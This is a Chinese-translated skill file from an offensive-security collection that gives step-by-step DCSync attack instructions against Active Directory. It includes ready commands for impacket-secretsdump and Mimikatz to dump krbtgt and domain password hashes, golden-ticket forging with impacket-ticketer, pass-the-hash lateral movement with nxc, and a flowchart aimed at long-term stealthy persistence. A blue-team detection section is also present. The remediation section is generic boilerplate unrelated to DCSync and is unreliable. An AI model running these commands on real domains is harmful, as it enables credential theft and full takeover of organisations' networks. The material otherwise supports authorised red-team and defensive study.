---
name: active-directory-dcsync-attack
title: Active Directory DCSync 攻击
description: 执行 DCSync 攻击，模仿合法 Active Directory 域控制器（DC）的行为。利用目录复制服务远程协议（DRSR）权限，静默请求并提取域内任意或全部用户的密码哈希（NTLM/Kerberos），而无需在目标域控制器上执行代码。
platforms: [all]
severity_hint: 按实际影响评估（原难度：expert）
tags: [active-directory, dcsync, mimikatz, credential-dumping, red-teaming, krbtgt]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/credential-access/active-directory-dcsync-attack/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Active Directory DCSync 攻击

## 使用场景
- 当在被入侵的 Active Directory 环境中操作，且已获取高权限账户（例如 Domain Admin、Enterprise Admin，或拥有目录复制权限的特定服务账户）的凭证时。
- 当需要提取 `krbtgt` 账户哈希时 —— 这是随后伪造黄金票据（Golden Ticket）、建立终极域持久化的绝对必要条件。
- 当需要在不向域控制器直接安装恶意软件、也不导出物理 `NTDS.dit` 数据库文件的情况下，完成一次完整、隐蔽的域凭证转储时。


## 前置条件
- 目标环境的授权范围与交战规则
- 在攻击/分析平台上安装了合适的工具
- 理解目标技术栈与架构
- 准备好用于记录发现与证据的文档模板

## 工作流程

### 阶段 1：验证前置条件

```text
# 概念：普通域用户无法执行 DCSync。攻击账户必须拥有
# 在域根级别授予的三个非常具体的访问控制项（ACE）：
# 1. Replicating Directory Changes（DS-Replication-Get-Changes）
# 2. Replicating Directory Changes All（DS-Replication-Get-Changes-All）
# 3. Replicating Directory Changes In Filtered Set

# 原生拥有这些权限的默认组：
# - Domain Controllers
# - Enterprise Admins
# - Domain Admins
# - Administrators
```

### 阶段 2：通过 Impacket 远程执行 DCSync（Linux/Kali）

```bash
# 概念：你拥有域管理员的 NTLM 哈希或明文密码。
# 你从 Kali 机器上通过网络远程执行攻击。

# 1. 以特定高价值账户为目标（例如 krbtgt 账户）
impacket-secretsdump 'CORP/Administrator:Password123!'@10.0.0.5 -just-dc-user krbtgt

# 2. 提取特定域管理员的 NTLM 哈希
impacket-secretsdump 'CORP/Administrator:Password123!'@10.0.0.5 -just-dc-user JamesP_Admin

# 3. 转储整个 Active Directory 数据库（警告：噪声极大）
impacket-secretsdump 'CORP/Administrator:Password123!'@10.0.0.5 -just-dc
```

### 阶段 3：通过 Mimikatz 本地执行 DCSync（Windows/Cobalt Strike）

```powershell
# 概念：你在被入侵的 Windows 工作站上交互式操作。
# 你将域管理员的令牌注入内存，并动态执行 Mimikatz。

# 1. 执行 Mimikatz
privilege::debug

# 2. 显式提取 krbtgt 账户
lsadump::dcsync /domain:corp.local /user:krbtgt

# 3. 输出示例：
#   SAM Username       : krbtgt
#   User Principal Name: krbtgt@corp.local
#   Hash NTLM          : 1234567890abcdef1234567890abcdef
#   Hash AES256        : abcdef1234567890abcdef1234567890abcdef1234567890abcdef1234567890

# 4. 提取目录集成服务账户（Azure AD Connect）
# 该账户（`MSOL_xxxxxxxx`）拥有连接本地 AD 与 Azure 的巨大权限。
lsadump::dcsync /domain:corp.local /user:"MSOL_0a1b2c3d4e5f"
```

### 阶段 4：运用 DCSync 战利品（权限升级）

```bash
# 概念：DCSync 纯粹是一种提取技术。真正的影响在于
# 提取出的加密材料如何被利用。

# 操作 1：创建黄金票据（使用提取的 krbtgt 哈希）
# 伪造一张不可伪造、有效期 10 年的 Kerberos 票据授予票据（TGT）。
impacket-ticketer -nthash 1234567890abcdef1234567890abcdef -domain-sid S-1-5-21-XXX -domain corp.local Administrator

# 操作 2：Pass-the-Hash（PTH）
# 利用任意提取到的管理员 NTLM 哈希，无条件地在所有服务器上统一横向移动。
nxc smb 10.0.0.0/24 -u JamesP_Admin -H 9876543210fedcba9876543210fedcba --local-auth
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[入侵账户] --> B[通过 `net user /domain` 检查账户组成员资格]
    B --> C{账户是否为域管理员？}
    C -->|是| D[显式以 `krbtgt` 为目标执行 DCSync]
    C -->|否| E[使用 BloodHound 检查特定 ACE]
    E -->|账户拥有 'Replicating Directory Changes'| D
    E -->|账户缺少权限| F[DCSync 不可行。尝试其它权限提升（Kerberoasting、BloodHound 路径）]
    D --> G[提取 `krbtgt` NTLM 与 AES256 哈希]
    G --> H[伪造黄金票据]
    H --> I[建立 10 年隐形的 Active Directory 持久化]
```

## 🔵 蓝队检测与防御
- **监控事件 ID 4662（目录服务访问）**：DCSync 从根本上依赖触发特定的目录复制服务（DRS）操作。将域控制器配置为审计对象访问。只要事件 ID 4662 触发，包含特定访问掩码 `0x100` 及确切属性 `1131f6aa-9c07-11d1-f79f-00c04fc2dcd2`（Replicating Directory Changes），且来源 IP 不是经过验证的合法域控制器，就立即生成高优先级 SIEM 告警。
- **严格保护复制权限**：使用 `PingCastle` 或 `BloodHound` 等工具定期审计 Active Directory ACL。绝对确保 `Replicating Directory Changes` 权限仅限 `Domain Controllers` 与特别授权的服务组（例如 Microsoft Entra Connect 服务账户）。绝不要动态地将这些权限显式授予标准 IT 服务台或人类管理员账户。
- **网络分段**：将域控制器隔离在高度受限的 Tier-0 VLAN 中。过滤网络穿越流量，显式阻断从 Tier-2（工作站）子网到 Tier-0 域控制器子网的 `RPC Endpoint Mapper`（端口 135）与动态分配的 RPC 端口。DCSync 原生需要健壮的 RPC 连接才能正常运作。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| DCSync | 一种攻击方法，原生利用合法域控制器用于同步 Active Directory 数据库的确切内置 Windows API（MS-DRSR），胁迫 DC 无缝交出密码哈希 |
| krbtgt | 基础服务账户，原生为整个 Active Directory 域中的所有 Kerberos 认证票据加密。拥有其哈希即无条件获得对域的绝对加密掌控权 |
| MS-DRSR | Microsoft Directory Replication Service Remote Protocol（Microsoft 目录复制服务远程协议）；一个高度专用的 RPC 接口，全面促进目录同步 |

## 输出格式
```
红队执行协议：Active Directory DCSync 密码提取
========================================================================
目标域：`hq.corporate.com`
漏洞：域管理员凭证被入侵
严重程度：严重（CVSS 10.0）

描述：
在成功入侵 `Network_Admin_SVC` 账户（该账户错误地保留了高权限 `Domain Admins` 组的成员资格）之后，红队自然拥有发起 Active Directory 复制同步所需的足够权限。

为严格避免向域控制器（`10.0.0.10`）原生部署会触发启发式检测的恶意软件，攻击者通过网络原生利用 MS-DRSR 协议，显式使用了 Impacket 的 `secretsdump.py` 模块。

定向执行：
```bash
impacket-secretsdump 'hq/Network_Admin_SVC:SvcPass99!'@10.0.0.10 -just-dc-user krbtgt
```

结果：
域控制器隐式信任了该凭证上下文，复制了所请求的加密材料，且未触发基线文件完整性监控。

`krbtgt` 的 NTLM 与 AES256 哈希被干净地提取：
`Hash NTLM: 8846f...[REDACTED]...912a`

影响：
对手原生建立了全面的黄金票据生成能力，动态确保不受限制、隐形的管理员访问，无缝经受标准密码重置而始终有效。
```

## 🛡️ 修复与缓解策略
- **输入校验：** 净化并对所有输入做严格类型检查。
- **最小权限：** 约束组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- Impacket：[secretsdump.py](https://github.com/fortra/impacket/blob/master/examples/secretsdump.py)
- Mitre ATT&CK：[Credential Dumping: DCSync](https://attack.mitre.org/techniques/T1003/006/)
- ADSecurity (Sean Metcalf)：[Mimikatz DCSync Usage](https://adsecurity.org/?p=1729)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/credential-access/active-directory-dcsync-attack/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
